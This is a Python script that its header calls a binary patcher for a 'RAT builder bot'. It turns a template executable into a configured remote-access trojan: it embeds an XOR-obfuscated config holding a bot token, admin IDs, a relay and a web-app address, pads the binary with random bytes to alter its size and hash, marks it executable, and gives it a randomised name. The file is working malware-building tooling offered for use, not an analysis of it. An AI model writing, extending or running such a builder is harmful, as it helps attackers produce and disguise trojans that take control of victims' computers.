#!/usr/bin/env python3
# builder.py — binary patcher for RAT builder bot
import json, os, struct, random, string

CONFIG_MAGIC = bytes([
    0xDE, 0xAD, 0xBE, 0xEF, 0xCA, 0xFE, 0xBA, 0xBE,
    0x13, 0x37, 0x42, 0x69, 0x66, 0x66, 0x66, 0x66,
])

def crc32(data):
    crc = 0xFFFFFFFF
    for b in data:
        crc ^= b
        for _ in range(8):
            mask = -(crc & 1) & 0xFFFFFFFF
            crc = (crc >> 1) ^ (0xEDB88320 & mask)
    return crc ^ 0xFFFFFFFF

def build_config_blob(token, admin_ids, relay, webapp):
    config = json.dumps({"t": token, "a": admin_ids, "r": relay, "w": webapp}, separators=(',', ':'))
    plain = config.encode('utf-8')
    xor_key = bytes(random.randint(0, 255) for _ in range(16))
    enc = bytes(b ^ xor_key[i % 16] for i, b in enumerate(plain))
    crc = crc32(plain)
    blob = CONFIG_MAGIC
    blob += struct.pack('<I', 16)
    blob += xor_key
    blob += struct.pack('<I', len(enc))
    blob += enc
    blob += struct.pack('<I', crc)
    blob += CONFIG_MAGIC
    return blob

def build_binary(template_path, output_path, token, admin_ids, relay, webapp, target_size=0):
    with open(template_path, 'rb') as f:
        binary = bytearray(f.read())
    if len(binary) > 48 and binary[-16:] == CONFIG_MAGIC:
        for i in range(len(binary) - 48, -1, -1):
            if binary[i:i+16] == CONFIG_MAGIC:
                binary = binary[:i]
                break
    config_blob = build_config_blob(token, admin_ids, relay, webapp)
    binary.extend(config_blob)
    original_size = len(binary)
    padded = False
    if target_size > 0 and target_size > len(binary):
        padding_size = target_size - len(binary)
        padding = bytes(random.randint(0, 255) for _ in range(padding_size))
        binary.extend(padding)
        padded = True
    with open(output_path, 'wb') as f:
        f.write(binary)
    os.chmod(output_path, 0o755)
    return {
        'output_path': output_path,
        'template_size': original_size - len(config_blob),
        'config_size': len(config_blob),
        'padding_size': len(binary) - original_size if padded else 0,
        'total_size': len(binary),
        'padded': padded,
    }

def generate_name(prefix='gms'):
    suffix = ''.join(random.choices(string.ascii_lowercase + string.digits, k=6))
    return f'{prefix}_{suffix}'
